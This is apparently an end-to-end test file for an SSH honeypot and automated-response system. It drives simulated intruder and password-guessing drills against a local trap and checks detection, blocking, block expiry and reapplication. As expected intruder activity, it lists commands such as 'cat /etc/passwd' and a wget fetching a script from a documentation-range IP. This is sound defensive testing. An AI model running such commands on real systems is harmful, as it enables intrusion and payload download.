import { readFileSync, readdirSync } from "node:fs";
import { join } from "node:path";
import { sshLogLineSchema } from "@night-watch/shared";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
// The test reaches into the ssh-trap's and traffic generator's sources so everything runs in one
// process; the agents package itself never depends on them.
import type { RunningSshTrap } from "../../ssh-trap/src/index.js";
import {
  closed,
  login,
  refusedEarly,
  startTestTrap,
  testEnv,
} from "../../ssh-trap/src/testing/client.js";
import { parseOptions } from "../../traffic/src/options.js";
import { runDrill } from "../../traffic/src/main.js";
import { createNightWatchApp, type NightWatchApp } from "./app.js";
import { readAgentsConfig } from "./config/env.js";
import { listActions } from "./db/actions.js";
import { listDecisions } from "./db/decisions.js";
import { listEvents } from "./db/events.js";
import { listIncidents } from "./db/incidents.js";
import { buildNightSummary } from "./report/summary.js";
import { readNightRecords } from "./report/records.js";
import { nightIdFor } from "@night-watch/shared";
import { nightWindow } from "./report/night.js";
import { cleanTempDirs, tempDir, testThresholds } from "./testing/support.js";

const TOKEN = "ssh-e2e-internal-token-0123456789-abcdefghij";
/** One clock for the ssh-trap and the agents, so the test can move past a block's expiry. */
let now = Date.now();
const clock = () => now;
const RULES = { timeZone: "UTC", cutoff: "12:00" };

let trap: RunningSshTrap;
let app: NightWatchApp;
let truthDir: string;
let dbPath: string;

beforeAll(async () => {
  // Loopback is NOT allowlisted here (only Tailscale), so the local drill counts as an attacker.
  trap = await startTestTrap(testEnv(tempDir("nw-ssh-e2e-trap-"), { NW_INTERNAL_TOKEN: TOKEN }), {
    now: clock,
  });
  truthDir = tempDir("nw-ssh-e2e-truth-");
  dbPath = `${tempDir("nw-ssh-e2e-db-")}/night-watch.db`;
  const config = readAgentsConfig({
    NW_DB_PATH: dbPath,
    NW_LOG_DIR: tempDir("nw-ssh-e2e-logs-"),
    NW_SSH_TRAP_LOG_DIR: trap.config.logDir,
    NW_SSH_TRAP_INTERNAL_URL: trap.controlUrl,
    NW_SSH_ALLOWLIST: "100.64.0.0/10",
    NW_INTERNAL_TOKEN: TOKEN,
  });
  app = createNightWatchApp({ config, thresholds: testThresholds(), provider: null, now: clock });
  await app.nightWatch.start();
});

afterAll(async () => {
  app.close();
  await trap.close();
  cleanTempDirs();
});

async function round(): Promise<void> {
  await app.nightWatch.maintain();
  app.nightWatch.tick();
  await app.nightWatch.idle();
}

function drill(pattern: "ssh-intruder" | "ssh-guessing") {
  const parsed = parseOptions(
    [
      "--pattern",
      pattern,
      "--ssh-target",
      `127.0.0.1:${String(trap.sshPort)}`,
      "--truth-dir",
      truthDir,
      "--intensity",
      "1",
    ],
    {},
  );
  if (parsed.kind !== "run") throw new Error("bad drill options");
  const lines: string[] = [];
  const io = { out: (l: string) => lines.push(l), err: (l: string) => lines.push(l) };
  return runDrill(parsed.options, io, { typeDelayMs: 20 }).then((code) => ({ code, lines }));
}

describe("the SSH watch, end to end", () => {
  it("detects an intruder, kicks and blocks it, and the block expires on its own", async () => {
    const { code, lines } = await drill("ssh-intruder");
    expect(code).toBe(0);
    expect(lines.at(-1)).toContain("logged in");
    // A second session from the same address that stays connected: the block must kick it.
    const lingering = await login({ port: trap.sshPort, username: "admin", password: "admin" });
    const kicked = closed(lingering);

    await round();

    const incident = listIncidents(app.db).find((i) => i.subject === "ssh:127.0.0.1");
    expect(incident?.triggers).toContain("ssh_intrusion");
    expect(incident?.signals.ssh?.commands).toEqual(
      expect.arrayContaining(["uname -a", "cat /etc/passwd", "wget http://203.0.113.50/x.sh"]),
    );
    const decision = listDecisions(app.db, incident?.id)[0];
    expect(decision).toMatchObject({
      finalAction: "block",
      finalDurationSeconds: 3600,
      targets: ["127.0.0.1"],
      policyRules: ["ssh_intrusion_blocks"],
    });
    expect(decision?.analysis).toMatchObject({ verdict: "attack", attack_type: "intrusion" });
    const [block] = listActions(app.db, { incidentId: incident?.id ?? -1 });
    expect(block).toMatchObject({ kind: "ssh_block", target: "127.0.0.1", status: "done" });
    await kicked;
    expect(trap.restrictions.blockOn("127.0.0.1")?.action_id).toBe(block?.actionId);
    expect(await refusedEarly(trap.sshPort)).toBe(true);
    const ends = readdirSync(trap.config.logDir)
      .flatMap((n) => readFileSync(join(trap.config.logDir, n), "utf8").trim().split("\n"))
      .map((l) => sshLogLineSchema.parse(JSON.parse(l)))
      .filter((l) => l.event === "session_end");
    expect(ends.map((l) => l.reason)).toContain("kicked");

    // Running again changes nothing: same action, no second block.
    await round();
    expect(listActions(app.db, { incidentId: incident?.id ?? -1 })).toHaveLength(1);

    // The morning report counts it, with what the intruder typed.
    const summary = buildNightSummary(
      readNightRecords(app.db, nightWindow(nightIdFor(now, RULES), RULES)),
      undefined,
      now,
    );
    expect(summary.ssh).toMatchObject({ intrusions: 2, intruders: 1, blocked_addresses: 1 });
    expect(summary.ssh.intruder_commands).toContain("uname -a");
    expect(summary.ssh.top_addresses).toEqual(["127.0.0.x"]);

    // An hour later the block is gone at both ends, with no one lifting it.
    now += 3_601_000;
    await round();
    expect(listActions(app.db, { incidentId: incident?.id ?? -1 })[0]?.status).toBe("expired");
    expect(listIncidents(app.db).find((i) => i.id === incident?.id)?.status).toBe("closed");
    expect(trap.restrictions.blockOn("127.0.0.1")).toBeUndefined();
    const again = await login({ port: trap.sshPort, username: "root", password: "root" });
    again.end();
  }, 30_000);

  it("puts a block back after the ssh-trap lost its state", async () => {
    // Past the 10-minute window, so the login that ended the last test is not counted again.
    now += 15 * 60_000;
    const { code } = await drill("ssh-guessing");
    expect(code).toBe(0);
    await round();
    const incident = listIncidents(app.db).find(
      (i) => i.subject === "ssh:127.0.0.1" && i.status !== "closed",
    );
    expect(incident?.triggers).toContain("ssh_guessing");
    const action = listActions(app.db, { incidentId: incident?.id ?? -1 })[0];
    // A repeat offender: the earlier block makes this one twice as long as a guesser's.
    expect(listDecisions(app.db, incident?.id)[0]).toMatchObject({
      finalAction: "block",
      finalDurationSeconds: 3600,
      policyRules: ["ssh_guessing_blocks", "ssh_repeat_offender"],
    });
    expect(action?.status).toBe("done");

    // The ssh-trap restarts with an empty state folder: the Responder notices the new boot ID.
    const env = testEnv(tempDir("nw-ssh-e2e-trap2-"), {
      NW_INTERNAL_TOKEN: TOKEN,
      NW_SSH_TRAP_LOG_DIR: trap.config.logDir,
    });
    await trap.close();
    trap = await startTestTrap(env, { now: clock });
    // Point the agents at the new control URL by rebuilding the app on the same database.
    app.close();
    app = createNightWatchApp({
      config: readAgentsConfig({
        NW_DB_PATH: dbPath,
        NW_LOG_DIR: tempDir("nw-ssh-e2e-logs2-"),
        NW_SSH_TRAP_LOG_DIR: trap.config.logDir,
        NW_SSH_TRAP_INTERNAL_URL: trap.controlUrl,
        NW_SSH_ALLOWLIST: "100.64.0.0/10",
        NW_INTERNAL_TOKEN: TOKEN,
      }),
      thresholds: testThresholds(),
      provider: null,
      now: clock,
    });
    await round();
    expect(trap.restrictions.blockOn("127.0.0.1")?.action_id).toBe(action?.actionId);
    expect(listEvents(app.db, { type: "ssh_trap_restarted" })).toHaveLength(1);
    expect(listEvents(app.db, { type: "action_reapplied" }).at(-1)?.actionId).toBe(
      action?.actionId,
    );
  }, 30_000);
});
